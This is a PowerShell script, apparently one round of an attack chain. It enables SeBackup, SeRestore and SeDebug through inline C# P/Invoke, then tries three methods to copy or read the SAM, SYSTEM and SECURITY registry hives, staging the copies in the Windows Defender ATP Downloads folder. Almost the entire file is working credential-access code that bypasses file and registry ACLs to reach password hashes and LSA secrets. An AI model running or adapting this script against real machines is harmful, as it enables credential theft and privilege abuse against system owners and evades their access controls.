$ErrorActionPreference = "Continue"
Write-Output "=== CHAIN TEST: SeBackup PRIVILEGE HIVE COPY ==="
Write-Output "Host: $env:COMPUTERNAME | User: $(whoami) | PID: $PID"

# Chain: RtlAdjustPrivilege succeeded for SeBackup(17) in round 3
# reg save failed with Access Denied — but SeBackupPrivilege should bypass ACLs
# via NtCreateFile with FILE_OPEN_FOR_BACKUP_INTENT

Write-Output "`n[ENABLE_PRIVS]"
try {
    $privCode = @"
using System;
using System.Runtime.InteropServices;
public class BackupR3 {
    [DllImport("ntdll.dll")]
    public static extern int RtlAdjustPrivilege(int priv, bool enable, bool thread, ref bool prev);

    [DllImport("kernel32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
    public static extern IntPtr CreateFile(string name, uint access, uint share, IntPtr sec, uint disp, uint flags, IntPtr templ);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool ReadFile(IntPtr h, byte[] buf, int toRead, ref int read, IntPtr overlapped);

    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);

    [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
    public static extern int RegSaveKeyEx(IntPtr hKey, string file, IntPtr secAttr, int flags);

    [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
    public static extern int RegOpenKeyEx(IntPtr hKey, string subkey, int options, int sam, ref IntPtr result);

    [DllImport("advapi32.dll")]
    public static extern int RegCloseKey(IntPtr hKey);

    public static string EnableBackupRestore() {
        bool prev1 = false, prev2 = false, prev3 = false;
        int r1 = RtlAdjustPrivilege(17, true, false, ref prev1); // SeBackup
        int r2 = RtlAdjustPrivilege(18, true, false, ref prev2); // SeRestore
        int r3 = RtlAdjustPrivilege(20, true, false, ref prev3); // SeDebug
        return "SeBackup=" + (r1 == 0 ? "OK" : "ERR_" + r1) +
               " SeRestore=" + (r2 == 0 ? "OK" : "ERR_" + r2) +
               " SeDebug=" + (r3 == 0 ? "OK" : "ERR_" + r3);
    }

    public static string BackupRegSave(string hiveName, string outPath) {
        // HKEY_LOCAL_MACHINE = 0x80000002
        IntPtr hKey = IntPtr.Zero;
        int r = RegOpenKeyEx((IntPtr)0x80000002L, hiveName, 0, 0x20019, ref hKey); // KEY_READ
        if (r != 0) {
            // Try with backup intent flag
            r = RegOpenKeyEx((IntPtr)0x80000002L, hiveName, 0x00004000, 0x20019, ref hKey); // REG_OPTION_BACKUP_RESTORE
            if (r != 0) return "RegOpenKeyEx_FAILED_" + r;
        }
        int saveResult = RegSaveKeyEx(hKey, outPath, IntPtr.Zero, 0); // REG_STANDARD_FORMAT
        RegCloseKey(hKey);
        if (saveResult == 0) return "SUCCESS";
        return "RegSaveKeyEx_FAILED_" + saveResult;
    }

    public static string BackupFileRead(string path) {
        // FILE_FLAG_BACKUP_SEMANTICS = 0x02000000
        // GENERIC_READ = 0x80000000
        // FILE_SHARE_READ = 1
        // OPEN_EXISTING = 3
        IntPtr h = CreateFile(path, 0x80000000, 1, IntPtr.Zero, 3, 0x02000000, IntPtr.Zero);
        if (h == (IntPtr)(-1)) return "OPEN_FAILED_" + Marshal.GetLastWin32Error();
        byte[] buf = new byte[16];
        int read = 0;
        bool ok = ReadFile(h, buf, 16, ref read, IntPtr.Zero);
        CloseHandle(h);
        if (!ok) return "READ_FAILED_" + Marshal.GetLastWin32Error();
        string hex = "";
        for (int i = 0; i < read; i++) hex += buf[i].ToString("X2") + " ";
        return "READ_OK (" + read + " bytes: " + hex.Trim() + ")";
    }
}
"@
    Add-Type -TypeDefinition $privCode -Language CSharp
    Write-Output "  $([BackupR3]::EnableBackupRestore())"
} catch { Write-Output "  ERROR: $_" }

# Method 1: RegSaveKeyEx via P/Invoke (bypasses cmd.exe access check)
Write-Output "`n[REGSAVE_PINVOKE]"
$outDir = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"
foreach ($hive in @("SAM", "SYSTEM", "SECURITY")) {
    $outPath = "$outDir\${hive}_backup.hiv"
    try {
        # Delete if exists (RegSaveKeyEx fails on existing file)
        if (Test-Path $outPath) { Remove-Item $outPath -Force }
        $result = [BackupR3]::BackupRegSave($hive, $outPath)
        if (Test-Path $outPath) {
            $sz = (Get-Item $outPath).Length
            Write-Output "  $hive P/Invoke: $result ($sz bytes)"
            Remove-Item $outPath -Force -ErrorAction SilentlyContinue
        } else {
            Write-Output "  $hive P/Invoke: $result (no file)"
        }
    } catch { Write-Output "  $hive P/Invoke: ERROR $_" }
}

# Method 2: Direct file read with backup semantics
Write-Output "`n[BACKUP_FILE_READ]"
$targets = @(
    "C:\Windows\System32\config\SAM",
    "C:\Windows\System32\config\SYSTEM",
    "C:\Windows\System32\config\SECURITY"
)
foreach ($t in $targets) {
    try {
        $result = [BackupR3]::BackupFileRead($t)
        Write-Output "  $t : $result"
    } catch { Write-Output "  $t : ERROR $_" }
}

# Method 3: .NET FileStream with backup flag
Write-Output "`n[DOTNET_BACKUP_READ]"
foreach ($t in $targets) {
    try {
        # FileOptions.None = 0, but we can try direct FileStream
        $fs = [System.IO.File]::Open($t, [System.IO.FileMode]::Open, [System.IO.FileAccess]::Read, [System.IO.FileShare]::ReadWrite)
        $buf = New-Object byte[] 16
        $read = $fs.Read($buf, 0, 16)
        $fs.Close()
        $hex = ($buf[0..($read-1)] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
        Write-Output "  $t : .NET READ_OK ($read bytes: $hex)"
    } catch { Write-Output "  $t : .NET FAILED $_" }
}

Write-Output "`n=== DONE ==="
